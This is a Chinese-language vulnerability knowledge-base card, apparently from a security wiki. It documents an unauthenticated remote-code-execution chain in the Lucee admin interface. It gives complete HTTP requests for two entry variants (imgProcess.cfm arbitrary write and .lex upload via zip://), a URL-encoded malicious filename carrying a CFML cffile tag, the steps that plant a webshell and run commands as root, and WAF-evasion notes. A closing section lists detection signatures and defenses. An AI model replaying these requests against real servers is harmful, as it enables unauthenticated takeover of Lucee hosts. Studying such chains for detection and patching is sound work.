---
id: web-java-component-lucee-admin-search-index-filename-cfml-injection-rce
title: Lucee 未授权访问 admin.search.index.cfm：恶意文件名作为 JSON 键写入 searchindex.cfm 触发 CFML 代码执行（imgProcess.cfm 任意写 / .lex 上传 zip:// 两种入口）
type: scenario
domain: web
path: web/java/component
technique: lucee-admin-cfm-filename-cfml-injection-searchindex
tags:
- java
- lucee
- cfml
- coldfusion
- unauthenticated
- file-write
- code-injection
- webshell
- rce
- waf-bypass
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V949
  verified_at: '2026-11-18T03:53:17+08:00'
  notes: 已对照原文与 3 张本地图片核对：图04 未登录 POST ext.applications.upload.cfm 上传 harshtest.lex，响应 key [ADMINTYPE] doesn't exist in the request scope 且 /opt/lucee/web/temp 已落文件（Lucee 5.2.9.31，仅环境版本不写入 affected_versions）；图05 恶意文件名 server.<cffile action=write file=#Url['f']# output=#Url['content']#>.cfm 内容 "#stText.Buttons.save#" 并 zip 为 payload.lex；图06 Burp Intruder 200 响应回显 uid=0(root)，与卡内变体 B 流程一致。原理链（request.admintype 检查前副作用 → imgProcess.cfm 可控文件名任意写 / .lex 上传 zip:// → admin.search.index.cfm 将文件名作为 JSON 键写入 dataDir/searchindex.cfm → CFML 解析执行 cffile 写马）与原文逐段吻合。原文未给具体受影响版本区间、CVE 尚在等待分配，卡内 cve 为空、affected_versions 未填，处理正确。dedup 候选（LNK、ThinkPHP 解压、vRealize 上传等）均不同产品/sink，非同链。
url: /docs/web/java/component/web-java-component-lucee-admin-search-index-filename-cfml-injection-rce/
draft: false
kb_aliases:
- Lucee 未授权 RCE
- Lucee 0day
- admin.search.index.cfm 文件名注入
- searchindex.cfm CFML 注入
- imgProcess.cfm 任意文件写
- .lex 上传 zip://
- Apple Lucee RCE
---

## 一句话结论

Lucee 管理后台的 CFM 文件在未登录时仍会执行完 `request.admintype` 鉴权检查之前的代码。攻击者可先用 `imgProcess.cfm` 的 `cffile action=write`（文件名由 `url.file` 控制）在临时目录写入一个**文件名本身含 CFML 标签**的文件，或用未鉴权的 `ext.applications.upload.cfm` 上传同构的 `.lex`（zip）文件；再调用未鉴权的 `admin.search.index.cfm`，把该目录当作 `luceeArchiveZipPath` 输入，其复制逻辑会把恶意文件名当成搜索索引键序列化进 `dataDir/searchindex.cfm`。该生成文件落在 Web 上下文后由 Lucee 按 CFML 解析，文件名中的 `<cffile action=write file=#Url['f']# output=#Url['content']#>` 随即执行，按请求参数写出任意 PHP/CFML webshell，最终未授权 RCE。

## 原理

- **鉴权检查时机缺陷**：Lucee 的 `admin/*.cfm` 本应要求管理员会话，脚本在较早位置检查 `request.admintype`，未通过时抛异常终止；但抛异常前的前置业务代码（文件上传、文件写入、目录复制等）已经执行。直接请求这些 CFM 即可在未认证状态下触发其副作用。
- **imgProcess.cfm 任意文件写**：代码为 `cffile action="write" file="#expandPath('{temp-directory}/admin-ext-thumbnails/')#\__#url.file#" Output="#form.imgSrc#" createPath="true"`。`url.file` 决定文件名、`form.imgSrc` 决定内容；Linux 下路径拼接要求 `__` 目录存在，而 `expandPath` 会创建缺失目录。虽然 `url.file` 含 `../` 可路径穿越，但在 Apple 场景被 WAF 拦截；不过仅利用“完全可控的文件名”就足够——可以在 `admin-ext-thumbnails/__/` 下创建名为 `server.<cffile action=write file=#Url['f']# output=#Url['content']#>.cfm`、内容为 `"#stText.Buttons.save#"` 的文件。
- **admin.search.index.cfm 的“复制”逻辑**：接受 `dataDir`（目标目录，可绝对路径）与 `luceeArchiveZipPath`（源，支持目录或 `zip://` 等 scheme）。它用 `cfdirectory action="list" ... filter="*.*.cfm"` 列出源中形如 `*.*.cfm` 的文件，把文件名去掉 `.cfm` 得到 `currAction`；随后在 `dataDir` 下找不到 `<currAction>.<lng>.txt` 时，把 `currAction`（即恶意文件名，点被替换为空格）作为 `pageContents[lng][currAction]` 的键；同时读取文件内容并用正则 `[''"##]stText\..+?[''"##]` 提取 `stText.…` 标记构造 `searchresults` 键。最终 `cffile action="write" ... file="#dataDir#searchindex.cfm" output="#serialize(searchresults)"` 把包含恶意文件名的 JSON 写入目标目录的 `searchindex.cfm`。
- **为什么能执行**：`searchindex.cfm` 是 `.cfm`，被 Lucee 当作模板解析。JSON 键里的 `<cffile ...>` 标签在解析期执行；`#Url['f']#`、`#Url['content']#` 从触发请求取参数，于是任意文件写入变为一句话 webshell 落地。文件内容里的 `"#stText.Buttons.save#"` 只是用来满足正则、让恶意文件名进入索引键。
- **老版本替代入口**：`imgProcess.cfm` 在旧版本不存在。`ext.applications.upload.cfm` 在未认证时先执行 `cffile action="upload"` 把 `extfile` 存到临时目录，随后才因 `request.adminType` 不存在抛错；扩展名检查为 `.lex`（Lucee 扩展包，本质是 zip）。于是把上述恶意文件名文件打成 `payload.lex` 上传，再把 `luceeArchiveZipPath` 设为 `zip:///…/payload.lex`，同一复制/索引逻辑会从 zip 内列出 `*.*.cfm` 文件名，后续完全相同。
- **WAF 对抗背景**：前端反向代理只放行后端 200/404，其余状态统一 403。因此参数是否正确可通过 200/403 判断；并避免在查询参数中使用 `../`，改用“纯文件名注入”的路径推进利用。

## 触发条件

- 目标运行 Lucee，且 `/lucee/admin/` 下的管理 CFM 可直接访问（未在反向代理/配置层禁止）。
- 版本满足其一：存在 `imgProcess.cfm`（较新版本）或 `ext.applications.upload.cfm` 可未认证上传 `.lex`（较早版本）。
- Lucee 进程对临时目录、`dataDir` 指定目录可写；生成的 `searchindex.cfm` 所在目录位于可被 Web 访问的 context 路径下。
- WAF 不拦截所用文件名/参数（不依赖查询参数中的 `../`）。
- 存在负载均衡时，写入与访问需落到同一节点（可用重复请求/爆破路径定位）。

## 利用步骤

变体 A：imgProcess.cfm 任意写（较新版本）

1. 生成恶意文件名（URL 编码后）并 POST 写入临时目录，内容用满足 `stText` 正则的标记：

   ```http
   POST /lucee/admin/imgProcess.cfm?file=%2F%73%65%72%76%65%72%2e%3c%63%66%66%69%6c%65%20%61%63%74%69%6f%6e%3d%77%72%69%74%65%20%66%69%6c%65%3d%23%55%72%6c%5b%27%66%27%5d%23%20%6f%75%74%70%75%74%3d%23%55%72%6c%5b%27%63%6f%6e%74%65%6e%74%27%5d%23%3e%2e%63%66%6d HTTP/1.1
   Content-Type: application/x-www-form-urlencoded

   imgSrc="#stText.Buttons.save#"
   ```

   即创建文件 `{temp}/admin-ext-thumbnails/__/server.<cffile action=write file=#Url['f']# output=#Url['content']#>.cfm`。

2. 触发复制/索引，生成 `searchindex.cfm` 到 Web 上下文目录：

   ```http
   GET /lucee/admin/admin.search.index.cfm?dataDir=/lucee/context/rootxharsh/&LUCEEARCHIVEZIPPATH=/lucee/temp/admin-ext-thumbnails/__/ HTTP/1.1
   ```

3. 访问生成的索引页，CFML 标签执行、按参数写 shell：

   ```http
   GET /lucee/rootxharsh/searchindex.cfm?f=PoC.cfm&content=cfml_shell HTTP/1.1
   ```

4. 访问 `/lucee/rootxharsh/PoC.cfm?cmd=id` 执行命令（演示环境返回 `uid=0(root)`）。

变体 B：.lex 上传 + zip://（旧版本）

1. 本地把恶意文件名文件（内容 `"#stText.x.f#"`）压缩为 `payload.lex`。
2. 未认证上传：

   ```http
   POST /lucee/admin/ext.applications.upload.cfm HTTP/1.1
   Content-Type: multipart/form-data; boundary=...

   --...
   Content-Disposition: form-data; name="extfile"; filename="harshtest.lex"
   Content-Type: application/octet-stream

   <payload.lex>
   ```

   响应虽报 `key [ADMINTYPE] doesn't exist in the request scope`，但文件已落在 Lucee 临时目录。
3. 用 zip:// 指向该包触发索引生成：

   ```http
   GET /lucee/admin/admin.search.index.cfm?dataDir=/lucee/context/exploit/&luceeArchiveZipPath=zip:///lucee/temp/payload.lex HTTP/1.1
   ```

4. 访问 `/lucee/exploit/searchindex.cfm?f=test.cfm&content=<shell>` 写出 webshell，再访问 `/lucee/exploit/test.cfm?cmd=id`（演示为 root 权限）。

## PoC

关键恶意文件名（两种入口共用）：

```text
server.<cffile action=write file=#Url['f']# output=#Url['content']#>.cfm
```

文件内容（满足索引正则）：

```text
"#stText.Buttons.save#"
```

核心两步：先把该文件名（可含 CFML 标签）落到 Lucee 可列出的目录/zip 中，再用 `admin.search.index.cfm` 让生成器把恶意文件名写入 Web 目录下的 `searchindex.cfm`；最后请求 `searchindex.cfm?f=<新shell名>&content=<shell内容>` 完成任意文件写。

## 变体与关联

- **入口变体**：除 `imgProcess.cfm`、`ext.applications.upload.cfm` 外，任何未在鉴权前终止、且能在磁盘上产生“可控文件名文件”的 Lucee admin CFM 都可作为第一阶段；`admin.search.index.cfm` 的 `dataDir`/`luceeArchiveZipPath` 也可换成其它 Lucee 支持的 scheme（`file://`、`zip://` 等）。
- **同类“生成文件中的文件名注入”**：PHP 系备份/索引功能把可控文件名写入生成的 `.php` 同样可触发代码执行；本卡的特殊点在于攻击面来自管理员 CFM 文件的鉴权顺序缺陷。
- **CFML 引擎关联**：ColdFusion（Adobe）与 Lucee 同为 CFML 引擎但产品不同，利用面不同：ColdFusion 见 [[web-java-component-coldfusion-cve-2023-26360-cfclient-template-rce]] 与 [[web-java-deser-coldfusion-cve-2023-29300-wddx-setter-jndi]]。
- **修复关联**：Lucee 官方通过限制对 admin CFM 文件的直接访问修复（管理端文件应只允许内部包含/鉴权后访问）。

## 检测与防御

- **检测（请求）**：未带管理员会话访问 `/lucee/admin/*.cfm`（尤其 `admin.search.index.cfm`、`imgProcess.cfm`、`ext.applications.upload.cfm`）；参数中出现 `dataDir`、`luceeArchiveZipPath`、`zip://`、`file://`；文件名或参数含 `<cffile`、`#Url[`、`stText.` 等 CFML 特征；随后访问形如 `/context/searchindex.cfm?f=…&content=…` 及新出现的 `.cfm` 文件。
- **检测（文件/主机）**：`admin-ext-thumbnails/__/` 出现含 CFML 标签的异常文件名；Web 上下文中出现非预期 `searchindex.cfm`；temp 目录出现 `.lex`；Lucee 进程写出新 `.cfm` 后立即被访问。
- **防御**：升级到已修复版本；在反向代理层禁止外部直接访问 `/lucee/admin/`（管理界面改为内网/VPN/白名单）；管理 CFM 文件不得通过 URL 直达；限制 Lucee 的 `zip://`/`file://` scheme 在用户可控路径中的使用；临时目录移出 Web 根并禁止 CFM 解析；WAF 对文件名中的编码 CFML/标签做拦截；最小化 Web 进程权限（演示中为 root，危害放大）。
